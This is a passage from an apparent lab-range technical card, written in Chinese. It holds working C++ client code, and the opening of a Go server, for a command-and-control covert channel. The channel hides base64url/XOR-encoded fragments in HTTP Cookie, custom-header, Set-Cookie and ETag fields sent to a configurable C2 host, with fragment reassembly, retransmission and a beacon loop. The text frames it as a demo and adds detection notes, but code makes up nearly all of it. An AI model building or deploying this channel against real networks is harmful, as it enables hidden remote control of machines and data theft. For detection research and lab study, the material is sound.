    const char* envCfg = std::getenv("CSKF_CONFIG");
    if (!fromCli.count("cfg_path") && envCfg && *envCfg) { c.cfg_path = envCfg; c.cfg_explicit = true; }
    std::string fileText;
    {
        std::ifstream f(c.cfg_path, std::ios::binary);
        if (f) fileText.assign(std::istreambuf_iterator<char>(f), std::istreambuf_iterator<char>());
        else if (c.cfg_explicit) throw CardError(1, "E_ARG", "explicit config not found");
    }
    if (!fileText.empty()) {
        int ec = 0;
        auto kv = parseJsonObject(fileText, ec);
        if (ec) throw CardError(3, "E_JSON", "config JSON invalid");
        auto pick = [&](const char* key, std::string& dst, const char* flag) {
            auto it = kv.find(key);
            if (it != kv.end() && !fromCli.count(flag)) dst = it->second;
        };
        pick("c2_host", c.host, "host"); pick("uri", c.uri, "uri"); pick("session_id", c.sid, "sid");
        pick("cookie_name", c.cookie_name, "cookie_name"); pick("header_name", c.header_name, "header_name");
        pick("log_level", c.log_level, "log_level"); pick("test_xor_key", c.xor_key, "test_xor_key");
        if (!fromCli.count("port") && kv.count("c2_port"))
            c.port = static_cast<uint16_t>(std::strtoul(kv["c2_port"].c_str(), nullptr, 10));
        if (!fromCli.count("chunk_chars") && kv.count("chunk_chars"))
            c.chunk_chars = static_cast<uint32_t>(std::strtoul(kv["chunk_chars"].c_str(), nullptr, 10));
    }
    auto envPick = [&](const char* name, std::string& dst, const char* flag) {
        const char* v = std::getenv(name);
        if (v && *v && !fromCli.count(flag)) dst = v;
    };
    envPick("CSKF_C2_HOST", c.host, "host"); envPick("CSKF_URI", c.uri, "uri"); envPick("CSKF_SESSION_ID", c.sid, "sid");
    envPick("CSKF_COOKIE_NAME", c.cookie_name, "cookie_name"); envPick("CSKF_HEADER_NAME", c.header_name, "header_name");
    envPick("CSKF_LOG_LEVEL", c.log_level, "log_level"); envPick("CSKF_TEST_XOR_KEY", c.xor_key, "test_xor_key");
    const char* ep = std::getenv("CSKF_C2_PORT");
    if (ep && *ep && !fromCli.count("port")) c.port = static_cast<uint16_t>(std::strtoul(ep, nullptr, 10));
    const char* ec = std::getenv("CSKF_CHUNK_CHARS");
    if (ec && *ec && !fromCli.count("chunk_chars")) c.chunk_chars = static_cast<uint32_t>(std::strtoul(ec, nullptr, 10));
    if (levelOf(c.log_level.c_str()) < 0 || (c.channel != "cookie" && c.channel != "header"))
        throw CardError(1, "E_ARG", "log_level or channel invalid");
    if (c.host.empty() || c.host.size() > 253 || c.host.find_first_of(" :/?#") != std::string::npos)
        throw CardError(1, "E_ARG", "c2_host invalid");
    if (c.uri.empty() || c.uri.size() > 256 || c.uri[0] != '/' || c.uri.find("//") != std::string::npos)
        throw CardError(1, "E_ARG", "uri invalid");
    if (c.sid.size() != 16 || c.sid.find_first_not_of("0123456789abcdef") != std::string::npos)
        throw CardError(1, "E_ARG", "session_id invalid");
    auto validName = [](const std::string& s, const char* chars) {
        return !s.empty() && s.size() <= 64 && s.find_first_not_of(chars) == std::string::npos;
    };
    if (!validName(c.cookie_name, "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_-") ||
        !validName(c.header_name, "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-"))
        throw CardError(1, "E_ARG", "cookie_name or header_name invalid");
    if (c.chunk_chars < 32 || c.chunk_chars > 1024 || c.rounds < 1 || c.rounds > 1000 ||
        c.drop_frag < 0 || c.drop_frag > 32 || c.xor_key.size() > 64)
        throw CardError(1, "E_ARG", "chunk_chars, rounds, drop_frag or test_xor_key out of range");
    g_logRank = levelOf(c.log_level.c_str());
    g_sid = c.sid;
    return c.log_level;
}
```
条件：见卡头前提；本段另需当前用户可读配置文件，`<TEST_XOR_KEY>` 仅测试占位（无编译期宏，建议环境变量注入）。
检测/噪声：读取配置不产生网络行为；失败时 `fatal` 日志只含短码与原因，不打印配置原文、密钥或 Cookie 值。

### 3. 客户端编码管线：模式位、测试 XOR、base64url 与分片重组

本段把演示任务/结果文本编码为 `1 字节模式位 + 可选测试 XOR + base64url 无填充`，按 `<CHUNK_CHARS>` 切成 `<seq>.<b64>` 分片，并提供反向重组。所有输入都在内存中完成，不写文件、不执行命令；模式位 `0x01` 只表示测试 XOR，不构成加密保护。

```cpp
// 头部Cookie隐写通道.cpp 第 3/6 段：编码管线与分片重组
// 输入：演示文本、<TEST_XOR_KEY>、起始 seq、<CHUNK_CHARS>；输出：Fragment 列表或还原文本。
// 失败分支：非法 base64url、模式位越界、seq 不连续或重复冲突均抛 E_VERIFY / E_FRAG。
static const char kB64[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
// base64urlEncode：按 RFC 4648 §5 输出无填充 base64url；输入任意字节串，返回纯 [A-Za-z0-9_-] 文本。
std::string base64urlEncode(const std::string& in) {
    std::string out;
    size_t i = 0, n = in.size();
    for (; i + 2 < n; i += 3) {
        uint32_t v = (static_cast<unsigned char>(in[i]) << 16) |
                     (static_cast<unsigned char>(in[i + 1]) << 8) | static_cast<unsigned char>(in[i + 2]);
        out += kB64[(v >> 18) & 63]; out += kB64[(v >> 12) & 63];
        out += kB64[(v >> 6) & 63]; out += kB64[v & 63];
    }
    if (n - i == 1) {
        uint32_t v = static_cast<unsigned char>(in[i]) << 16;
        out += kB64[(v >> 18) & 63]; out += kB64[(v >> 12) & 63];
    } else if (n - i == 2) {
        uint32_t v = (static_cast<unsigned char>(in[i]) << 16) | (static_cast<unsigned char>(in[i + 1]) << 8);
        out += kB64[(v >> 18) & 63]; out += kB64[(v >> 12) & 63]; out += kB64[(v >> 6) & 63];
    }
    return out;
}
static int b64val(char c) {
    if (c >= 'A' && c <= 'Z') return c - 'A';
    if (c >= 'a' && c <= 'z') return c - 'a' + 26;
    if (c >= '0' && c <= '9') return c - '0' + 52;
    if (c == '-') return 62;
    if (c == '_') return 63;
    return -1;
}
// base64urlDecode：严格解码无填充 base64url；拒绝 '='、空白、非法字符与 1 字符余数（E_VERIFY）。
bool base64urlDecode(const std::string& in, std::string& out) {
    out.clear();
    if (in.empty() || in.find('=') != std::string::npos || in.size() % 4 == 1) return false;
    uint32_t acc = 0; int bits = 0;
    for (char c : in) {
        int v = b64val(c);
        if (v < 0) return false;
        acc = (acc << 6) | static_cast<uint32_t>(v); bits += 6;
        if (bits >= 8) { bits -= 8; out += static_cast<char>((acc >> bits) & 0xFF); }
    }
    // 非 4 倍数时检查尾部未使用位为 0，保证编码唯一性
    if (bits && (acc & ((1u << bits) - 1u)) != 0) return false;
    return true;
}
// xorTransform：以测试密钥重复异或；密钥为空时原样返回（明文模式）。非密码学保护。
std::string xorTransform(const std::string& in, const std::string& key) {
    if (key.empty()) return in;
    std::string out = in;
    for (size_t i = 0; i < out.size(); ++i) out[i] = static_cast<char>(out[i] ^ key[i % key.size()]);
    return out;
}
// encodeFragments：模式位 + 测试 XOR + base64url 后按 chunkChars 切片，并分配 1..65535 循环 seq。
std::vector<Fragment> encodeFragments(const std::string& plain, const std::string& key,
                                      uint32_t seqStart, size_t chunkChars) {
    std::string framed;
    framed += key.empty() ? '\0' : '\1';  // 模式位：0=明文，1=测试 XOR
    framed += xorTransform(plain, key);
    std::string b64 = base64urlEncode(framed);
    std::vector<Fragment> out;
    uint32_t seq = seqStart;
    for (size_t i = 0; i < b64.size(); i += chunkChars, seq = nextSeq(seq))
        out.push_back({seq, b64.substr(i, chunkChars)});
    return out;
}
// parseCell：把 "<seq>.<b64>" 拆成序号与片段；seq 非 0 且 ≤65535，b64 不得含 '.' 或 '='。
bool parseCell(const std::string& cell, uint32_t& seq, std::string& b64) {
    size_t dot = cell.find('.');
    if (dot == std::string::npos || dot == 0 || dot + 1 >= cell.size()) return false;
    std::string num = cell.substr(0, dot);
    b64 = cell.substr(dot + 1);
    if (num.size() > 5 || b64.size() > 4096 || b64.find('.') != std::string::npos) return false;
    unsigned long v = 0;
    for (char c : num) { if (c < '0' || c > '9') return false; v = v * 10 + static_cast<unsigned>(c - '0'); }
    if (v == 0 || v > kSeqMax) return false;
    seq = static_cast<uint32_t>(v);
    return true;
}
// decodeFragments：按 seq 升序验证 1..65535 循环连续后拼接、解码、去模式位并逆 XOR。
// 失败分支：序号缺口、重复冲突、非法 base64url 或模式位非 0/1 返回 false，由调用方记 E_FRAG/E_VERIFY。
bool decodeFragments(std::vector<Fragment> frags, const std::string& key, std::string& plain,
                     std::string& errDetail) {
    if (frags.empty()) { errDetail = "E_FRAG: empty fragment set"; return false; }
    std::sort(frags.begin(), frags.end(), [](const Fragment& a, const Fragment& b) { return a.seq < b.seq; });
    std::set<uint32_t> seen;
    std::string b64;
    uint32_t expected = frags[0].seq;
    for (const auto& f : frags) {
        if (f.seq != expected) {
            if (seen.count(f.seq)) { errDetail = "E_FRAG: duplicate seq " + std::to_string(f.seq); return false; }
            errDetail = "E_FRAG: missing seq " + std::to_string(expected); return false;
        }
        seen.insert(f.seq); b64 += f.b64; expected = nextSeq(f.seq);
    }
    std::string framed;
    if (!base64urlDecode(b64, framed) || framed.empty()) {
        errDetail = "E_VERIFY: base64url decode failed"; return false;
    }
    unsigned char mode = static_cast<unsigned char>(framed[0]);
    if (mode > 1) { errDetail = "E_VERIFY: unknown mode byte"; return false; }
    if (mode == 1 && key.empty()) { errDetail = "E_VERIFY: xor flag without test key"; return false; }
    plain = xorTransform(framed.substr(1), mode == 1 ? key : std::string());
    return true;
}
```
条件：见卡头前提；本段另需两端 `<CHUNK_CHARS>` 与 `<TEST_XOR_KEY>` 一致（密钥为空即明文模式）。
检测/噪声：纯内存计算，无独立网络或文件行为；base64url 片段高熵与 `seq.` 前缀特征随主流程（上行头与下行 Set-Cookie）暴露。

### 4. 客户端 WinHTTP 会话与上行头构造

本段封装 WinHTTP 会话/连接/请求句柄的 RAII 清理，按 `cookie` 或 `header` 通道把分片加入请求头，并附加固定 UA 与可选的 `If-None-Match`。构造时逐项核对单 Cookie 4096 字节与总头 16 KiB 预算，超限按 `E_FRAME` 拒绝，不发送被截断的头。

```cpp
// 头部Cookie隐写通道.cpp 第 4/6 段：WinHTTP 会话封装与上行头构造
// 输入：Cfg、Fragment 列表、可选 ETag、测试丢片序号；输出：已装配请求头的 HINTERNET 请求句柄。
// 失败分支：WinHTTP 调用失败返回 false 由调用方归 E_NET/E_TIMEOUT；头超预算抛 E_FRAME。
struct HttpConn {
    HINTERNET session = nullptr, connect = nullptr, request = nullptr;
    // 析构：逆序关闭请求、连接与会话句柄，保证任何异常分支都不泄漏 WinHTTP 资源。
    ~HttpConn() {
        if (request) WinHttpCloseHandle(request);
        if (connect) WinHttpCloseHandle(connect);
        if (session) WinHttpCloseHandle(session);
    }
    HttpConn() = default;
    HttpConn(const HttpConn&) = delete;
    HttpConn& operator=(const HttpConn&) = delete;
};
// openRequest：建立 NO_PROXY 直连会话、设置 5s 超时并创建 GET <URI> 请求对象。
bool openRequest(const Cfg& c, HttpConn& h) {
    h.session = WinHttpOpen(L"CSKF-Lab-HeaderCookie/1.0", WINHTTP_ACCESS_TYPE_NO_PROXY,
                            WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!h.session) return false;
    std::wstring whost(c.host.begin(), c.host.end());
    h.connect = WinHttpConnect(h.session, whost.c_str(), c.port, 0);
    if (!h.connect) return false;
    std::wstring wuri(c.uri.begin(), c.uri.end());
    h.request = WinHttpOpenRequest(h.connect, L"GET", wuri.c_str(), nullptr,
                                   WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
    if (!h.request) return false;
    // 四参数依次为 DNS、TCP 连接、请求发送、响应接收超时（毫秒）；0/-1 为无限，本卡不用。
    return WinHttpSetTimeouts(h.request, 5000, 5000, 5000, 5000) != 0;
}
// addHeader：单次 WinHttpAddRequestHeaders 包装；-1 表示以 NUL 结尾，flags 控制追加与合并。
bool addHeader(HINTERNET hReq, const std::string& line, DWORD flags) {
    std::wstring w = toWide(line);  // WinHttpAddRequestHeaders 需要 LPCWSTR，长度 -1 表示 NUL 结尾
    return WinHttpAddRequestHeaders(hReq, w.c_str(), -1, flags) != 0;
}
// addUplinkHeaders：按通道把 "<seq>.<b64>" 加入 Cookie 或 X-<HEADER_NAME>，并附带 UA 与 If-None-Match。
// 返回 false 表示 WinHTTP 调用失败；头预算超限直接抛 E_FRAME，让主循环按 413 语义处理。
bool addUplinkHeaders(const Cfg& c, HttpConn& h, const std::vector<Fragment>& frags,
                      int dropFrag, const std::string& ifNoneMatch) {
    if (!addHeader(h.request, "User-Agent: CSKF-Lab-HeaderCookie/1.0", WINHTTP_ADDREQ_FLAG_ADD)) return false;
    if (!addHeader(h.request, "Accept: */*", WINHTTP_ADDREQ_FLAG_ADD)) return false;
    if (!addHeader(h.request, "Connection: keep-alive", WINHTTP_ADDREQ_FLAG_ADD)) return false;
    size_t used = 60;  // 预留固定头与请求行的粗略字节数，确保总头不超过 16 KiB
    std::string prefix = c.channel == "cookie" ? ("Cookie: " + c.cookie_name + "=")
                                               : ("X-" + c.header_name + ": ");
    bool first = true;
    for (const auto& f : frags) {
        if (dropFrag > 0 && static_cast<int>(f.seq) == dropFrag) continue;  // 靶场缺片测试旋钮
        std::string cell = std::to_string(f.seq) + "." + f.b64;
        size_t cost = c.cookie_name.size() + 1 + cell.size() + 2;  // name=value 加分隔符
        if (cost > kMaxCookieBytes || used + cost > kMaxHeaderBytes)
            throw CardError(3, "E_FRAME", "uplink header budget exceeded");
        DWORD flags = WINHTTP_ADDREQ_FLAG_ADD;
        std::string line = prefix + cell;
        if (c.channel == "cookie") {
            // 首片 ADD，后续片以分号合并，构成 Cookie: <COOKIE_NAME>=<seq>.<b64>; ...
            if (!first) flags |= WINHTTP_ADDREQ_FLAG_COALESCE_WITH_SEMICOLON;
        } else {
            // 自定义头以逗号合并；base64url 与 '.' 不含逗号，因此不会歧义。
            if (!first) flags |= WINHTTP_ADDREQ_FLAG_COALESCE_WITH_COMMA;
            line = "X-" + c.header_name + ": " + cell;
        }
        if (!addHeader(h.request, line, flags)) return false;
        used += cost; first = false;
    }
    if (!ifNoneMatch.empty()) {
        // ETag 值只允许 base64url 字符，原样加双引号作为 If-None-Match 回传。
        if (ifNoneMatch.find_first_not_of("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_") != std::string::npos)
            throw CardError(3, "E_VERIFY", "etag charset invalid");
        std::string line = "If-None-Match: \"" + ifNoneMatch + "\"";
        if (line.size() > kMaxCookieBytes || used + line.size() > kMaxHeaderBytes)
            throw CardError(3, "E_FRAME", "If-None-Match budget exceeded");
        if (!addHeader(h.request, line, WINHTTP_ADDREQ_FLAG_ADD)) return false;
    }
    return true;
}
```
条件：见卡头前提；本段另需直连 `<C2_HOST>:<C2_PORT>`；`--drop-frag` 与 `--force-wrap` 仅靶场自检使用。
检测/噪声：产生 WinHTTP 会话与 TCP 连接（Sysmon 3、WinHTTP ETW），请求携带非浏览器 UA 与 `<COOKIE_NAME>` 或 `X-<HEADER_NAME>` 高熵分片；日志 `uplink.sent` 只记片数、长度与 `seq` 区间。

### 5. 客户端响应头解析、Set-Cookie 重组与 ETag 判定

本段用 `WINHTTP_QUERY_RAW_HEADERS_CRLF` 一次取回全部响应头，解析状态码、`Set-Cookie` 分片与 `ETag` token，随后按 seq 重组下行并判断是否需要保留或清除 `If-None-Match`。解析只接受 `<COOKIE_NAME>` 对应项，拒绝超 `<CHUNK_CHARS>` 与非法 base64url，避免把无关业务 Cookie 误当通道数据。

```cpp
// 头部Cookie隐写通道.cpp 第 5/6 段：响应头解析、Set-Cookie 重组与 ETag 判定
// 输入：HINTERNET 请求句柄、Cfg；输出：状态码、下行文本、下一轮 ETag、错误短码。
// 失败分支：查询头失败归 E_NET；非法分片或 ETag token 归 E_FRAG/E_VERIFY。
struct DownResult {
    int status = 0;
    std::string plain, etag, err;
    bool complete = false, wrap = false;
    uint32_t downRound = 0, total = 0, have = 0;
};
// queryRawHeaders：先以空缓冲取长度，再读取全部原始响应头（CRLF 分隔）。
bool queryRawHeaders(HINTERNET hReq, std::string& raw) {
    DWORD len = 0;
    if (!WinHttpQueryHeaders(hReq, WINHTTP_QUERY_RAW_HEADERS_CRLF, WINHTTP_HEADER_NAME_BY_INDEX,
                             nullptr, &len, WINHTTP_NO_HEADER_INDEX) && GetLastError() != ERROR_INSUFFICIENT_BUFFER)
        return false;
    std::vector<char> buf(len / sizeof(wchar_t) + 4, 0);
    if (!WinHttpQueryHeaders(hReq, WINHTTP_QUERY_RAW_HEADERS_CRLF, WINHTTP_HEADER_NAME_BY_INDEX,
                             buf.data(), &len, WINHTTP_NO_HEADER_INDEX)) return false;
    // 原始头为 UTF-16LE；按 wchar_t 单元逐字符取低 7 位，仅 ASCII 头名与值参与后续解析。
    raw.clear();
    const wchar_t* w = reinterpret_cast<const wchar_t*>(buf.data());
    size_t n = len / sizeof(wchar_t);
    for (size_t i = 0; i < n && w[i]; ++i) raw += static_cast<char>(w[i] & 0x7F);
    return true;
}
// parseEtagToken：解码 "sid|down_round|total|have|hash8" 的 base64url token 并校验会话与计数。
bool parseEtagToken(const std::string& token, const Cfg& c, DownResult& d) {
    std::string raw;
    if (!base64urlDecode(token, raw)) return false;
    std::vector<std::string> parts;
    size_t pos = 0;
    while (true) {
        size_t next = raw.find('|', pos);
        parts.push_back(raw.substr(pos, next == std::string::npos ? next : next - pos));
        if (next == std::string::npos) break;
        pos = next + 1;
    }
    if (parts.size() != 5 || parts[0] != c.sid || parts[4].size() != 8) return false;
    auto num = [](const std::string& s, uint32_t& v) {
        if (s.empty() || s.size() > 5) return false;
        unsigned long x = 0;
        for (char ch : s) { if (ch < '0' || ch > '9') return false; x = x * 10 + static_cast<unsigned>(ch - '0'); }
        v = static_cast<uint32_t>(x); return true;
    };
    if (!num(parts[1], d.downRound) || !num(parts[2], d.total) || !num(parts[3], d.have)) return false;
    return d.downRound >= 1 && d.total >= 1 && d.have <= d.total;
}
// parseResponse：从原始响应头提取 Set-Cookie 分片与 ETag，并调用 decodeFragments 重组下行。
bool parseResponse(const Cfg& c, HINTERNET hReq, DownResult& d) {
    DWORD code = 0, len = sizeof(code);
    if (!WinHttpQueryHeaders(hReq, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                             WINHTTP_HEADER_NAME_BY_INDEX, &code, &len, WINHTTP_NO_HEADER_INDEX))
        return false;
    d.status = static_cast<int>(code);
    if (d.status != 200) {
        // 非 200 无下行分片；按 D02 短码 classify，供主循环区分重传、退避与致命错误。
        if (d.status == 409) d.err = "E_FRAG: server requested fragment retransmit";
        else if (d.status == 401) d.err = "E_AUTH: session rejected";
        else if (d.status == 404) d.err = "E_NOT_FOUND: URI not found";
        else if (d.status == 400) d.err = "E_VERIFY: bad request";
        else if (d.status == 413) d.err = "E_FRAME: header size exceeded";
        else if (d.status == 429) d.err = "E_RATE_LIMIT: server busy";
        else if (d.status == 503) d.err = "E_INTERNAL: server unavailable";
        else d.err = "E_NET: unexpected HTTP status";
        return false;
    }
    std::string raw;
    if (!queryRawHeaders(hReq, raw)) return false;
    std::string etagRaw;
    std::vector<Fragment> frags;
    size_t pos = 0, headerBytes = 0;
    while (pos < raw.size()) {
        size_t end = raw.find("\r\n", pos);
        if (end == std::string::npos) end = raw.size();
        std::string line = trimStr(raw.substr(pos, end - pos));
        headerBytes += line.size() + 2;
        if (headerBytes > kMaxHeaderBytes) { d.err = "E_FRAME: response headers exceed 16KiB"; return false; }
        pos = end + 2;
        size_t colon = line.find(':');
        if (colon == std::string::npos) continue;
        std::string key = lowerStr(trimStr(line.substr(0, colon)));
        std::string val = trimStr(line.substr(colon + 1));
        if (key == "etag") {
            if (val.size() >= 2 && val.front() == '"' && val.back() == '"') etagRaw = val.substr(1, val.size() - 2);
        } else if (key == "set-cookie") {
            // 只取首个分号前的 name=value，忽略 Path/HttpOnly 等属性。
            size_t semi = val.find(';');
            std::string pair = trimStr(val.substr(0, semi == std::string::npos ? semi : semi));
            std::string pname = c.cookie_name + "=";
            if (pair.compare(0, pname.size(), pname) != 0) continue;
            uint32_t seq = 0; std::string b64;
            if (!parseCell(pair.substr(pname.size()), seq, b64) || b64.size() > c.chunk_chars + 2) {
                d.err = "E_FRAG: invalid Set-Cookie fragment"; return false;
            }
            frags.push_back({seq, b64});
        }
    }
    if (etagRaw.empty()) { d.err = "E_VERIFY: missing ETag"; return false; }
    if (!parseEtagToken(etagRaw, c, d)) { d.err = "E_FRAG: invalid ETag token"; return false; }
    d.etag = etagRaw;
    if (!decodeFragments(frags, c.xor_key, d.plain, d.err)) return false;
    if (d.plain.size() > 16 || d.plain.find_first_of("\r\n") != std::string::npos) {
        d.err = "E_VERIFY: downlink demo text invalid"; return false;
    }
    d.complete = true;
    return true;
}
```
条件：见卡头前提；本段另需服务端返回 200 且头中含 `<COOKIE_NAME>` 分片与合法 ETag token；非 200 响应只解析状态码。
检测/噪声：响应头 `Set-Cookie` 与 `ETag` 在明文采集点或代理 `http.log` 中可见；日志 `downlink.complete`/`downlink.missing` 只记片数、`have/total` 与摘要，不打印头值。

### 6. 客户端状态机、缺片重传、只读自检与入口

本段实现固定轮次的主循环：每轮生成演示上行文本、编码分片、发送请求，并按状态码处理 200 下行确认、409 `E_FRAG` 缺片/回绕重传、429/503 退避与其他失败。`--selftest` 只做配置校验与内存编解码往返，不建连、不写文件；`main` 统一把异常映射为 D02 退出码 0–4。

```cpp
// 头部Cookie隐写通道.cpp 第 6/6 段：状态机、缺片重传、只读自检与 main
// 输入：命令行与四层配置；输出：stderr JSON Lines、stdout 自检摘要、退出码 0–4。
// 失败分支：连续 3 次 409/429/503 或网络错误退出对应分类码；成功完成 rounds 轮后退出 0。
static bool sendRound(const Cfg& c, HttpConn& h, const std::vector<Fragment>& frags,
                      int dropFrag, const std::string& inm) {
    return addUplinkHeaders(c, h, frags, dropFrag, inm) &&
           WinHttpSendRequest(h.request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                              WINHTTP_NO_REQUEST_DATA, 0, 0, 0) &&
           WinHttpReceiveResponse(h.request, nullptr);
}
// runClient：按 c.rounds 执行头字段往返；维护 tx_seq 与下一轮 If-None-Match。
int runClient(const Cfg& c) {
    HttpConn h;
    if (!openRequest(c, h)) throw CardError(2, "E_NET", "WinHTTP session/connect failed");
    uint32_t txSeq = c.force_wrap ? kSeqMax - 1u : 1u;  // --force-wrap 从 65534 起触发回绕
    std::string ifNoneMatch, lastTaskHash;
    int fragRetries = 0, busyRetries = 0;
    for (uint32_t round = 1; round <= c.rounds; ++round) {
        if (h.request) { WinHttpCloseHandle(h.request); h.request = nullptr; }
        if (!WinHttpOpenRequest(h.connect, L"GET", std::wstring(c.uri.begin(), c.uri.end()).c_str(),
                                nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, 0) ||
            !WinHttpSetTimeouts(h.request, 5000, 5000, 5000, 5000))
            throw CardError(2, "E_NET", "WinHttpOpenRequest failed");
        // 上行内容为演示状态/结果摘要，不含命令与真实载荷；哈希只用于日志关联。
        std::string uplink = "S|r=" + std::to_string(round) + "|d=" + lastTaskHash;
        auto frags = encodeFragments(uplink, c.xor_key, txSeq, c.chunk_chars);
        int drop = (round == 1) ? c.drop_frag : 0;
        emitLog(1, "INFO", "uplink.sent", 0, "channel=" + c.channel + " frags=" + std::to_string(frags.size()) +
                " mode=" + (c.xor_key.empty() ? "plain" : "xor"), "", "", static_cast<int>(uplink.size()));
        if (!sendRound(c, h, frags, drop, ifNoneMatch)) {
            DWORD e = GetLastError();
            throw CardError(2, e == ERROR_WINHTTP_TIMEOUT ? "E_TIMEOUT" : "E_NET", "request/response failed");
        }
        DownResult d;
        if (!parseResponse(c, h.request, d)) {
            if (d.status == 409 && d.err.find("E_FRAG") == 0) {
                emitLog(2, "WARN", "uplink.retransmit", 3, "server requested fragment retransmit", d.err.c_str());
                if (++fragRetries > 3) throw CardError(3, "E_FRAG", "retransmit limit reached");
                txSeq = (txSeq + frags.size() > kSeqMax - 4) ? 1u : txSeq;  // 回绕时重置起始序号
                --round; continue;  // 以新 seq 重发同一轮上行
            }
            if (d.status == 401) throw CardError(4, "E_AUTH", "server rejected session");
            if (d.status == 404) throw CardError(1, "E_NOT_FOUND", "URI not found");
            if (d.status == 400) throw CardError(3, "E_VERIFY", "server rejected request");
            if (d.status == 413) throw CardError(3, "E_FRAME", "server rejected header size");
            if ((d.status == 429 || d.status == 503) && ++busyRetries <= 3) {
                emitLog(2, "WARN", "server.retry", 2, "temporary server error", d.err.c_str());
                --round; continue;
            }
            std::string shortCode = d.err.substr(0, d.err.find(':'));
            if (shortCode.empty()) shortCode = "E_NET";
            int code = (d.status == 429 || d.status == 503) ? 2 : (d.status >= 400 && d.status < 500 ? 3 : 2);
            throw CardError(code, shortCode.c_str(), "response rejected");
        }
        fragRetries = 0; busyRetries = 0;
        lastTaskHash = fnv1a8(d.plain);
        if (d.complete) {
            emitLog(1, "INFO", "downlink.complete", 0,
                    "down_round=" + std::to_string(d.downRound) + " have=" + std::to_string(d.have) +
                    "/" + std::to_string(d.total) + " digest=" + lastTaskHash,
                    "", "", static_cast<int>(d.plain.size()));
            ifNoneMatch = d.etag;  // 下一轮通过 If-None-Match 原样回传
        } else {
            emitLog(2, "WARN", "downlink.missing", 3, "downlink incomplete; omit If-None-Match", d.err.c_str());
            ifNoneMatch.clear();   // 不确认，促使服务端重发完整下行
        }
        txSeq = (txSeq + frags.size() > kSeqMax - 4) ? 1u : nextSeq(frags.back().seq);
    }
    return 0;
}
// runSelftest：只读校验配置与内存编解码往返，不调用 WinHTTP、不写任何文件。
int runSelftest(const Cfg& c) {
    std::string plain = "demo|selftest";
    auto frags = encodeFragments(plain, c.xor_key, 1, c.chunk_chars);
    std::string back, detail;
    if (!decodeFragments(frags, c.xor_key, back, detail) || back != plain)
        throw CardError(3, "E_VERIFY", "in-memory codec selftest failed");
    std::printf("selftest ok: host=%s port=%u uri=%s channel=%s frags=%zu no_network=1\n",
                c.host.c_str(), c.port, c.uri.c_str(), c.channel.c_str(), frags.size());
    return 0;
}
// main：程序入口；加载配置后分流 --help/--selftest/主循环，统一记录 fatal 与退出码。
int main(int argc, char** argv) {
    Cfg c;
    try {
        std::string lvl = loadConfig(argc, argv, c);
        if (c.help) { std::printf("R-C2X-56 client: --config --host --port --uri --channel cookie|header --rounds N --selftest\n"); return 0; }
        emitLog(1, "INFO", "config.loaded", 0, "config loaded: log_level=" + lvl +
                " channel=" + c.channel + " chunk_chars=" + std::to_string(c.chunk_chars) +
                " xor=" + (c.xor_key.empty() ? "off" : "on"));
        if (c.selftest) return runSelftest(c);
        int rc = runClient(c);
        emitLog(1, "INFO", "client.done", 0, "rounds completed");
        return rc;
    } catch (const CardError& e) {
        emitLog(3, "ERROR", "fatal", e.code, "aborted", std::string(e.shortCode) + ": " + e.detail);
        return e.code;
    } catch (const std::exception&) {
        emitLog(3, "ERROR", "fatal", 2, "aborted: unexpected exception", "E_INTERNAL");
        return 2;
    }
}
```
条件：见卡头前提；`--drop-frag` 与 `--force-wrap` 仅用于靶场触发 409 重传分支，默认关闭；正常完成 `c.rounds` 轮后关闭全部 WinHTTP 句柄。
检测/噪声：固定 UA 与周期 `Cookie`/`X-<HEADER_NAME>` 请求形成高频头字段往返；`If-None-Match` 随 ETag 逐轮出现；日志按 `uplink.retransmit`/`downlink.missing` 区分缺片与回绕分支，不写头值。

### 7. Go 服务端包声明、配置结构与严格 JSON 解析

本段给出服务端 `头部Cookie隐写通道.go` 的导入、构建期可覆盖的靶场默认变量、长度上限常量、错误类型与配置结构，以及严格 JSON 对象解析 `strictJSONObject`。它用 `json.Decoder` 逐 token 读取，拒绝重复键、BOM、非 UTF-8、超 1 MiB 与尾随内容，并给出字符串与整数字段的取值辅助。

```go
// 头部Cookie隐写通道.go 第 1/6 段：包声明、配置结构与严格 JSON 解析
// 用途：R-C2X-56 自建靶场服务端；按 Cookie 名或 X-<HEADER_NAME> 拆片重组，回 Set-Cookie/ETag。
// 输入：命令行 / CSKF_* 环境变量 / JSON 配置 / 构建期 ldflags；输出：Config 或 CardError。
// 边界：仅回环监听、内存演示任务队列；不执行命令、不写载荷文件、不含真实密钥与地址。
package main

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"hash/fnv"
	"io"
	"net"
	"net/http"
	"os"
	"os/signal"
	"sort"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
	"unicode/utf8"
)

// D02 第 6.2 节构建期注入变量：go build -ldflags "-X main.defaultConfigPath=..."；
// 仅为隔离靶场默认值，真实地址与密钥不得编译进源码。
var defaultConfigPath = "./cskf.json"

const (
	seqMax         = 65535 // 分片序号上界，超过即回绕到 1
	maxCookieBytes = 4096  // 单 Cookie 约 4 KiB 上限
	maxHeaderBytes = 16384 // 请求与响应总头约 16 KiB 上限
)

// CardError：把 D02 退出码（0–4）与错误短码传到 main 统一记日志。
type CardError struct {
	Code   int
	Short  string
	Detail string
}

func (e *CardError) Error() string { return e.Short + ": " + e.Detail }

// Config：四层合并后的服务端配置；XORKey 为空表示明文模式，非空表示测试 XOR。
type Config struct {
	Host, URI, SID, CookieName, HeaderName, LogLevel, ConfigPath, XORKey string
	Port, ChunkChars, DropDownFrag                                       int
	ConfigExplicit, Selftest, Help                                       bool
}

// strictJSONObject：严格解析顶层 JSON 对象，拒绝 BOM、非 UTF-8、重复键、超 1 MiB 与尾随内容。
func strictJSONObject(data []byte) (map[string]json.RawMessage, error) {
	if len(data) > 1048576 || strings.HasPrefix(string(data), "\uFEFF") || !utf8.Valid(data) {
